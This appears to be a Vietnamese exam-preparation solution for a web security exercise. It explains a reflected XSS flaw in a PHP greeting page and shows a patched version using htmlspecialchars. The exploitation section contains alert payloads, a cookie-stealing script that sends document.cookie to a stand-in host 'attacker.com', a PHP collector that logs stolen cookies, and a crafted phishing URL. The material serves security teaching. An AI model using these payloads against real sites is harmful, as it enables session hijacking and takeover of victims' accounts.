# TỐT NGHIỆP 2 - BÀI TẬP 01: KHAI THÁC LỖ HỔNG REFLECTED XSS (HELLO.PHP)

> **Dạng đề thi thực hành**: Phân tích mã nguồn, tìm lỗ hổng, xây dựng kịch bản khai thác và sửa lỗi an toàn.
> **Trọng số điểm thi**: ~2.7 - 3.0 điểm.
> **Nguồn bài tập**: `Tong_hop_bai_tap_tung_buoi_TN2.docx` (Bài tập 01).
> **Đối chiếu giảng viên**: Cô giáo chữa chi tiết trong video `TN2 buổi 5` (từ phút 01:00 đến 25:00).

---

## 1. Đề bài và Mã nguồn gốc

Cho một trang web có mã nguồn như sau:

```php
<!DOCTYPE html>
<html>
<head>
</head>
<body>
<div id="main">
<h1> Web Security </h1>
<p>Nhập họ và tên của bạn:</p>
<form action="hello.php" method="GET">
<p><label for="firstname">Họ:</label><br />
<input type="text" id="firstname" name="firstname"></p>
<p><label for="lastname">Tên:</label><br />
<input type="text" id="lastname" name="lastname"></p>
<button type="submit" name="form" value="submit">Go </button>
</form>
<?php
if(isset($_GET["firstname"]) && isset($_GET["lastname"]))
{
    $firstname = $_GET["firstname"];
    $lastname = $_GET["lastname"];
    if($firstname == "" or $lastname == "")
    {
        echo "<font color=\"red\">Vui lòng nhập đầy đủ họ và tên!</font>";
    }
    else
    {
        echo "Xin chào " . $firstname . " " . $lastname;
    }
}
?>
</div>
</body>
</html>
```

**Yêu cầu**:
1. Mô tả hoạt động của trang web.
2. Phân tích, tìm lỗ hổng an toàn trong mã nguồn.
3. Thực hiện kịch bản khai thác lỗ hổng an toàn đã tìm được.
4. Chỉnh sửa mã nguồn để đảm bảo an toàn cho chức năng này.

---

## 2. Lời giải chi tiết chuẩn bài thi tốt nghiệp

### 2.1. Mô tả hoạt động của trang web
- **Giao diện người dùng (Client-side)**:
  - Trang web có tiêu đề cấp 1 `<h1> Web Security </h1>` và một dòng hướng dẫn người dùng "Nhập họ và tên của bạn:".
  - Một biểu mẫu (HTML Form) gồm 2 ô nhập văn bản:
    - Ô "Họ" (input field có `name="firstname"`).
    - Ô "Tên" (input field có `name="lastname"`).
  - Một nút bấm gửi biểu mẫu có tên `form` với nhãn hiển thị là **"Go"** (`type="submit"`).
  - Phương thức truyền dữ liệu được chỉ định là `GET` (`method="GET"`), gửi tới trang đích `hello.php` (`action="hello.php"`).
- **Quy trình xử lý ở phía máy chủ (Server-side)**:
  - Khi người dùng nhấn nút "Go", trình duyệt tạo một yêu cầu HTTP GET kèm theo các tham số trên thanh địa chỉ URL:
    `hello.php?firstname=<giá_trị>&lastname=<giá_trị>&form=submit`
  - Mã nguồn PHP kiểm tra xem cả hai tham số `firstname` và `lastname` đã được gửi lên hay chưa bằng hàm `isset()`.
  - Nếu đã tồn tại, script gán giá trị nhận được vào 2 biến cục bộ `$firstname` và `$lastname`.
  - Script tiếp tục kiểm tra điều kiện:
    - Nếu một trong hai biến rỗng (`$firstname == "" or $lastname == ""`), máy chủ in ra dòng thông báo lỗi màu đỏ:
      `<font color="red">Vui lòng nhập đầy đủ họ và tên!</font>`
    - Nếu cả hai biến đều có dữ liệu, máy chủ nối chuỗi và in thông điệp chào mừng ra màn hình:
      `echo "Xin chào " . $firstname . " " . $lastname;`

---

### 2.2. Phân tích và tìm lỗ hổng an toàn
- **Lỗ hổng an toàn**: **Cross-Site Scripting dạng phản xạ (Reflected XSS - CWE-79)**.
- **Nguyên nhân gốc rễ trong mã nguồn**:
  - Dòng lệnh gây lỗi trực tiếp:
    ```php
    echo "Xin chào " . $firstname . " " . $lastname;
    ```
  - Hai biến `$firstname` và `$lastname` nhận dữ liệu trực tiếp từ người dùng thông qua mảng toàn cục `$_GET`:
    ```php
    $firstname = $_GET["firstname"];
    $lastname = $_GET["lastname"];
    ```
  - Ứng dụng **không hề kiểm tra, chuẩn hóa dữ liệu đầu vào (Input Validation)** và **không thực hiện mã hóa ký tự HTML đầu ra (Output Encoding)** trước khi in trực tiếp vào cây phân cấp DOM của tài liệu HTML.
  - Các ký tự đặc biệt trong ngữ cảnh HTML như `<`, `>`, `"`, `'`, `&` được trình duyệt hiểu là các thẻ HTML/JavaScript hợp lệ thay vì văn bản thuần túy.

---

### 2.3. Kịch bản khai thác lỗ hổng (Exploitation Scenario)

#### Kịch bản 1: Khai thác chứng minh lỗ hổng (Proof of Concept - PoC)
1. **Mục tiêu**: Kích hoạt hộp thoại cảnh báo JavaScript trên trình duyệt của nạn nhân để chứng minh mã độc được thực thi.
2. **Payload tấn công**:
   - Trường Họ (`firstname`): `Nguyen`
   - Trường Tên (`lastname`): `<script>alert('XSS_SUCCESS');</script>`
     hoặc sử dụng payload thẻ ảnh: `<img src=x onerror=alert(document.domain)>`
3. **Đường link khai thác độc hại (Malicious URL)** do kẻ tấn công tạo ra:
   ```
   http://target.com/hello.php?firstname=Nguyen&lastname=%3Cscript%3Ealert(%27XSS_SUCCESS%27)%3B%3C%2Fscript%3E&form=submit
   ```
4. **Kết quả**:
   - Mã HTML do server sinh ra và trả về client:
     ```html
     Xin chào Nguyen <script>alert('XSS_SUCCESS');</script>
     ```
   - Trình duyệt phân tích cú pháp (parse) thẻ `<script>` và thực thi lệnh JavaScript, lập tức bật hộp thoại `XSS_SUCCESS` trên màn hình.

---

#### Kịch bản 2: Khai thác nâng cao - Đánh cắp phiên làm việc của người dùng (Cookie Stealing / Session Hijacking)
Theo lời dặn của cô giáo trong buổi học: "Để lấy được điểm tuyệt đối, cần mô tả kịch bản khai thác hoàn chỉnh bao gồm việc kẻ tấn công chiếm phiên đăng nhập của nạn nhân".

1. **Chuẩn bị của kẻ tấn công**:
   - Kẻ tấn công dựng một máy chủ web lắng nghe tại địa chỉ `http://attacker.com/steal.php` với mã nguồn lưu lại tham số `cookie`:
     ```php
     <?php
     $cookie = $_GET['cookie'];
     file_put_contents("stolen_cookies.txt", $cookie . "\n", FILE_APPEND);
     ?>
     ```
2. **Xây dựng Payload đánh cắp Cookie**:
   ```html
   <script>
   var img = new Image();
   img.src = 'http://attacker.com/steal.php?cookie=' + encodeURIComponent(document.cookie);
   </script>
   ```
3. **Tiến hành phát tán**:
   - Kẻ tấn công mã hóa URL và gửi đường link này cho nạn nhân (qua email, mạng xã hội, tin nhắn lừa đảo):
     ```
     http://target.com/hello.php?firstname=Admin&lastname=%3Cscript%3Enew%20Image().src=%22http://attacker.com/steal.php?cookie=%22+document.cookie;%3C/script%3E&form=submit
     ```
4. **Hậu quả**:
   - Khi nạn nhân (đang đăng nhập trên hệ thống) nhấp vào link, trình duyệt của nạn nhân tự động đọc chuỗi `document.cookie` (chứa `PHPSESSID`) và gửi âm thầm về máy chủ của kẻ tấn công.
   - Kẻ tấn công lấy được Session ID, sửa cookie của mình và chiếm đoạt hoàn toàn tài khoản của nạn nhân mà không cần biết mật khẩu.

---

### 2.4. Chỉnh sửa mã nguồn để đảm bảo an toàn

#### Biện pháp khắc phục:
1. Sử dụng hàm **`htmlspecialchars()`** của PHP để mã hóa toàn bộ các ký tự đặc biệt nguy hiểm trước khi in ra trình duyệt:
   - `<` chuyển thành `&lt;`
   - `>` chuyển thành `&gt;`
   - `&` chuyển thành `&amp;`
   - `"` chuyển thành `&quot;`
   - `'` chuyển thành `&#039;` (khi sử dụng cờ `ENT_QUOTES`).
2. Chỉ định rõ chuẩn mã hóa ký tự `UTF-8`.
3. Khuyến nghị chuyển phương thức từ `GET` sang `POST` để tránh lộ dữ liệu trên URL và lịch sử duyệt web.

#### Mã nguồn sau khi sửa đổi an toàn tuyệt đối:

```php
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <title>Web Security - Safe</title>
</head>
<body>
<div id="main">
<h1> Web Security </h1>
<p>Nhập họ và tên của bạn:</p>
<form action="<?php echo htmlspecialchars($_SERVER["SCRIPT_NAME"], ENT_QUOTES, 'UTF-8'); ?>" method="POST">
<p><label for="firstname">Họ:</label><br />
<input type="text" id="firstname" name="firstname"></p>
<p><label for="lastname">Tên:</label><br />
<input type="text" id="lastname" name="lastname"></p>
<button type="submit" name="form" value="submit">Go </button>
</form>
<?php
// Kiểm tra dữ liệu gửi qua POST
if(isset($_POST["firstname"]) && isset($_POST["lastname"]))
{
    // Cắt bỏ khoảng trắng thừa ở hai đầu
    $firstname = trim($_POST["firstname"]);
    $lastname = trim($_POST["lastname"]);
    
    if($firstname === "" || $lastname === "")
    {
        echo "<font color=\"red\">Vui lòng nhập đầy đủ họ và tên!</font>";
    }
    else
    {
        // Vá lỗ hổng XSS bằng htmlspecialchars với cờ ENT_QUOTES và charset UTF-8
        $safe_firstname = htmlspecialchars($firstname, ENT_QUOTES, 'UTF-8');
        $safe_lastname = htmlspecialchars($lastname, ENT_QUOTES, 'UTF-8');
        
        echo "Xin chào " . $safe_firstname . " " . $safe_lastname;
    }
}
?>
</div>
</body>
</html>
```
